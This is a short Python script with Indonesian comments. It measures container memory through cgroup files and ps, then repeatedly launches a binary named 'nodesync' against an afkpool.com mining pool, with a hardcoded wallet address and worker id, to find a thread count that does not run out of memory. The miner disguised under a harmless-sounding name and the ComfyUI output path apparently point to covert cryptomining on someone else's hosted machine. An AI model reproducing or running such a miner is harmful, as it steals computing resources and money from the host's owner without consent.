"""Ukur memori NYATA yang tersedia untuk miner + cari thread aman."""
import subprocess
import time

WALLET = "RAZ8wF3oCMvBJ9pGyJQd6auovdvxv7iona8W8chUhjr8ngBjvtAMisKoVXqgQRbSDGjV4jRqWd6YCp7kBvshn3oJ7Bdt3"
WORKER = "5b4b169f09"
LOG = "/app/ComfyUI/output/mem_real.txt"
POOL = "afk+tls://bnt-eu.afkpool.com:29545"


def bash(c, t=200):
    try:
        r = subprocess.run(["bash", "-lc", c], capture_output=True, text=True, timeout=t)
        return ((r.stdout or "") + (r.stderr or "")).strip()
    except subprocess.TimeoutExpired:
        return "TIMEOUT"
    except Exception as e:
        return "EXC:" + str(e)


o = ["=== MEM REAL " + time.strftime("%H:%M:%S") + " ==="]

# 1. limit & pemakaian cgroup
o.append("cgroup_limit: " + bash(
    "cat /sys/fs/cgroup/memory.max 2>/dev/null; cat /sys/fs/cgroup/memory.current 2>/dev/null"))
o.append("cgroup_peak: " + bash("cat /sys/fs/cgroup/memory.peak 2>/dev/null"))

# 2. TOP pemakai memori di container
o.append("top_mem: " + bash(
    "ps -eo rss,comm --no-headers --sort=-rss | head -8 | awk '{printf \"%.1fGB %s\\n\", $1/1048576, $2}'"))

# 3. free vs cgroup (perlihatkan bedanya)
o.append("free: " + bash("free -g | head -2"))

# 4. cgroup v2 memory.stat (anon vs file cache)
o.append("memstat: " + bash(
    "grep -E '^(anon|file|slab|kernel) ' /sys/fs/cgroup/memory.stat 2>/dev/null | "
    "awk '{printf \"%s %.1fGB\\n\", $1, $2/1073741824}'"))

# 5. Uji thread kecil bertahap: 1,2,3,4 -- mana yang OOM
for t in (1, 2, 3):
    r = bash(
        "cd /tmp/mw && timeout 60 ./nodesync -a bnt -o " + POOL + " -u " + WALLET + "." + WORKER +
        " -t %d --no-gpu >/tmp/t%d.log 2>&1; echo EXIT=$?; "
        "grep -E 'H/s|require|Killed' /tmp/t%d.log | tail -2" % (t, t, t), t=90)
    o.append("t%d: %s" % (t, r.replace("\n", " || ")))

open(LOG, "w").write("\n\n".join(o))
